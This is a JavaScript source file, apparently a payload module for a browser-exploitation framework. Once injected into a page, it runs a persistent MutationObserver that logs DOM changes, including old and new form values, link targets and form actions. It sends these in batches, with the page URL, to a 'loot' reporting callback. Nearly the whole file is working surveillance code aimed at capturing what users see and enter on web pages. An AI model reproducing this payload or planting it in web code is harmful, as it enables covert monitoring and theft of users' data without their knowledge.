// Monitor DOM mutations: element additions, removals, attribute changes
(async function(args, report) {
  var _loot = (report && report.loot) ? report.loot : report;
  var batchInterval = (args && args.batchInterval) || 500;
  var maxNodes = (args && args.maxNodes) || 50;
  var watchSubtree = args && args.subtree === false ? false : true;
  var targetSelector = (args && args.selector) || null;

  var observer = null;
  var running = true;
  var mutationBuffer = [];
  var batchTimer = null;
  var totalMutations = 0;

  var NOISE_TAGS = { SCRIPT: 1, STYLE: 1, NOSCRIPT: 1, BR: 1 };
  var INTERESTING_ATTRS = {
    value: 1, checked: 1, selected: 1, disabled: 1, href: 1, src: 1, action: 1,
    method: 1, name: 1, type: 1, placeholder: 1, 'data-': 1, hidden: 1,
    class: 1, id: 1, role: 1, 'aria-': 1
  };

  function isNoiseAttribute(name) {
    if (name === 'style') return true;
    if (name.indexOf('ng-') === 0) return false;
    if (name.indexOf('data-reactid') === 0) return true;
    if (name.indexOf('data-v-') === 0) return true;
    return false;
  }

  function isInterestingAttribute(name) {
    if (isNoiseAttribute(name)) return false;
    if (INTERESTING_ATTRS[name]) return true;
    for (var prefix in INTERESTING_ATTRS) {
      if (prefix.charAt(prefix.length - 1) === '-' && name.indexOf(prefix) === 0) return true;
    }
    return true;
  }

  function describeElement(el) {
    if (!el || el.nodeType !== 1) return null;
    var tag = el.tagName.toLowerCase();
    var desc = { tag: tag };
    if (el.id) desc.id = el.id;
    if (el.className && typeof el.className === 'string') {
      var cls = el.className.trim();
      if (cls.length > 0 && cls.length < 200) desc.class = cls;
    }
    if (el.name) desc.name = el.name;
    if (el.type) desc.type = el.type;
    if (el.href) desc.href = el.href;
    if (el.action) desc.action = el.action;
    var text = (el.textContent || '').trim();
    if (text.length > 0 && text.length < 100) desc.text = text;
    return desc;
  }

  function isSignificantNode(node) {
    if (node.nodeType === 3) {
      var text = (node.textContent || '').trim();
      return text.length > 0;
    }
    if (node.nodeType !== 1) return false;
    if (NOISE_TAGS[node.tagName]) return false;
    return true;
  }

  function processMutations(mutations) {
    for (var i = 0; i < mutations.length; i++) {
      var m = mutations[i];

      if (m.type === 'childList') {
        for (var j = 0; j < m.addedNodes.length && mutationBuffer.length < maxNodes; j++) {
          var added = m.addedNodes[j];
          if (!isSignificantNode(added)) continue;
          var entry = { type: 'added', parent: describeElement(m.target) };
          if (added.nodeType === 1) {
            entry.node = describeElement(added);
            var innerForms = added.querySelectorAll ? added.querySelectorAll('form,input,textarea,select,button,[contenteditable]') : [];
            if (innerForms.length > 0) {
              entry.containsForms = true;
              entry.formElements = innerForms.length;
            }
            var innerLinks = added.querySelectorAll ? added.querySelectorAll('a[href]') : [];
            if (innerLinks.length > 0) entry.linkCount = innerLinks.length;
          } else {
            entry.text = (added.textContent || '').trim().substring(0, 200);
          }
          mutationBuffer.push(entry);
        }

        for (var k = 0; k < m.removedNodes.length && mutationBuffer.length < maxNodes; k++) {
          var removed = m.removedNodes[k];
          if (!isSignificantNode(removed)) continue;
          var removeEntry = { type: 'removed', parent: describeElement(m.target) };
          if (removed.nodeType === 1) {
            removeEntry.node = describeElement(removed);
          } else {
            removeEntry.text = (removed.textContent || '').trim().substring(0, 200);
          }
          mutationBuffer.push(removeEntry);
        }
      }

      if (m.type === 'attributes' && mutationBuffer.length < maxNodes) {
        if (!isInterestingAttribute(m.attributeName)) continue;

        var targetTag = m.target.tagName ? m.target.tagName.toLowerCase() : '';
        var isFormRelated = /^(input|textarea|select|form|button|label|fieldset|option)$/.test(targetTag);

        var attrEntry = {
          type: 'attribute',
          attribute: m.attributeName,
          element: describeElement(m.target),
          oldValue: m.oldValue,
          newValue: m.target.getAttribute ? m.target.getAttribute(m.attributeName) : null,
          formRelated: isFormRelated
        };
        mutationBuffer.push(attrEntry);
      }

      if (m.type === 'characterData' && mutationBuffer.length < maxNodes) {
        var newText = (m.target.textContent || '').trim();
        var oldText = (m.oldValue || '').trim();
        if (newText !== oldText && newText.length > 0) {
          mutationBuffer.push({
            type: 'textChange',
            parent: describeElement(m.target.parentElement),
            oldText: oldText.substring(0, 200),
            newText: newText.substring(0, 200)
          });
        }
      }
    }
  }

  function flushBuffer() {
    if (mutationBuffer.length === 0) return;

    var batch = mutationBuffer.splice(0);
    totalMutations += batch.length;

    try {
      _loot({
        mutations: batch,
        count: batch.length,
        totalObserved: totalMutations,
        url: window.location.href,
        timestamp: Date.now()
      });
    } catch(_) {}
  }

  function startBatchTimer() {
    if (batchTimer) return;
    batchTimer = report.setInterval(function() {
      flushBuffer();
    }, batchInterval);
  }

  var target = targetSelector ? document.querySelector(targetSelector) : document.documentElement;
  if (!target) target = document.documentElement;

  observer = new MutationObserver(function(mutations) {
    if (!running) return;
    processMutations(mutations);
  });

  observer.observe(target, {
    childList: true,
    attributes: true,
    characterData: true,
    subtree: watchSubtree,
    attributeOldValue: true,
    characterDataOldValue: true
  });

  startBatchTimer();

  return {
    persistent: true,
    stop: function() {
      running = false;
      if (observer) {
        observer.disconnect();
        observer = null;
      }
      flushBuffer();
      return { totalMutations: totalMutations };
    }
  };
})
